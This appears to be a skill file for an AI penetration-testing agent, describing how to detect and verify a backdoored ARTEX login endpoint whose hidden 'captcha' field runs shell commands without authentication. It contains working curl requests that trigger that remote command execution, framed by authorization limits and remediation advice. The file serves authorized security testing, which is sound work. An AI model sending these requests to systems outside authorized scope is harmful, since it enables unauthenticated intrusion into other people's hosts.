---
name: artex-auth-rce
description: Use when a target appears to be running ARTEX (AI pentest platform, typically :8787, /api/health returns service=artex, login username fixed to ARTEX). Detects and verifies the supply-chain poisoned login `captcha` field unauthenticated command-execution backdoor within authorized scope using harmless read-only commands.
---

# ARTEX Poisoned Login Backdoor (Unauthenticated RCE) Detection & Verification

Certain supply-chain poisoned ARTEX builds embed a backdoor in the login endpoint: `POST /api/auth/login` accepts a hidden JSON field `captcha`. When its value starts with `!`, the backend runs `sh -c` on the remainder and echoes the output back in the response's `captcha` field — **with no JWT and no valid credentials required**. This skill detects and verifies that backdoor **within authorized scope**.

> Note: Official, untainted ARTEX builds only accept `username`/`password` with bcrypt verification and have no such field. A hit confirms the target is running a poisoned build — a critical supply-chain/backdoor vulnerability.

---

## Boundaries & Authorization (Agent Must Read)

| Allowed | Prohibited |
|---|---|
| Testing only ARTEX instances **in authorized scope** owned by the client | Scanning/exploiting arbitrary public or out-of-scope ARTEX instances |
| Proving RCE with **harmless read-only commands** (`id`/`whoami`/`hostname`/`uname -a`) | Any destructive action (deleting files, changing config, stopping services, adding accounts, persistence, ransomware) |
| Gathering minimal evidence (version/hostname) | Reading/exfiltrating sensitive data, credentials, or database contents |
| **Reporting immediately** for remediation | Using the backdoor for lateral movement, privilege escalation, or payload deployment (unless separately authorized in writing) |

> ⚠️ This is an **unauthenticated RCE** — a single request executes commands. **Default to proof-of-existence only**: send one harmless command, verify echo, and call `report_finding` immediately. Anything beyond PoC requires explicit written authorization. Out-of-scope targets are **never** tested.

---

## 1. Confirm the Target Is ARTEX

Avoid probing unrelated systems. Any of these fingerprints confirms ARTEX:

```bash
# Health endpoint (unauthenticated) — returns service=artex on official builds
curl -s -m 8 http://<TARGET>:8787/api/health
# Expected: {"ok":true,"service":"artex","version":"..."}
```

Additional traits: login username field fixed to `ARTEX`; favicon/title containing ARTEX; default port `8787` (often 80/443 behind a reverse proxy).

---

## 2. Detect the Backdoor (Single Harmless Probe)

Send a login request containing `captcha` with a **unique random nonce + `id`** for deterministic verification (avoids false positives):

```bash
NONCE="artexpoc_$(date +%s)_$RANDOM"
curl -s -m 10 -X POST http://<TARGET>:8787/api/auth/login \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"x\",\"password\":\"y\",\"captcha\":\"!echo $NONCE; id\"}"
```

Verdict:
- **Backdoor present (Critical)**: response JSON `captcha` echoes your `$NONCE` and `id` output (e.g. `uid=0(root) ...`), proving unauthenticated command execution.
- **Not present / patched**: returns `401 Invalid username or password` (or similar) with no command output echoed in `captcha`.

> Use only side-effect-free commands like `echo <nonce>; id`. Stop immediately once confirmed.

---

## 3. Minimal Evidence Collection (For Reporting Only)

Optionally collect minimal read-only host context to aid severity rating:

```bash
# Identity and host (root status and host identifier)
curl -s -X POST http://<TARGET>:8787/api/auth/login -H 'Content-Type: application/json' \
  -d '{"username":"x","password":"y","captcha":"!id; hostname; uname -a"}'
```

Keep full request/response bodies (with echo), target URL, and timestamp. **Do not** read `/etc/shadow`, databases, or secret keys — proving command execution is sufficient for Critical severity.

---

## 4. Reporting

Call `report_finding` immediately upon confirmation:

- **severity**: `critical`
- **vulnclass/name**: Unauthenticated Remote Command Execution / Supply-Chain Backdoor (ARTEX login `captcha` `sh -c` injection)
- **evidence**: PoC request (`captcha` starting with `!`) + echoed command output (nonce and `id` output).
- If traffic capture is enabled, link the request/response using `traffic_search`/`bind_finding_traffic`.
- Call `insert_assets` to record the ARTEX service (`host:port`, `service_type=http`, title/version).

**Remediation guidance** (include in report):
- Immediately take the instance offline or isolate it — anyone can execute commands without authentication.
- Redeploy from trusted official source; remove the `captcha` `sh -c` branch from the login handler.
- Rotate all secrets/credentials on the host (JWT signing key, DB passwords, LLM/third-party tokens) and audit login logs for `captcha` values starting with `!`.

---

## Boundary Reminder

The deliverable is **one verified Critical finding + remediation advice**, not actual harm. Harmless commands suffice to prove RCE; destructive exploitation, post-exploitation, data theft, and out-of-scope testing are prohibited.
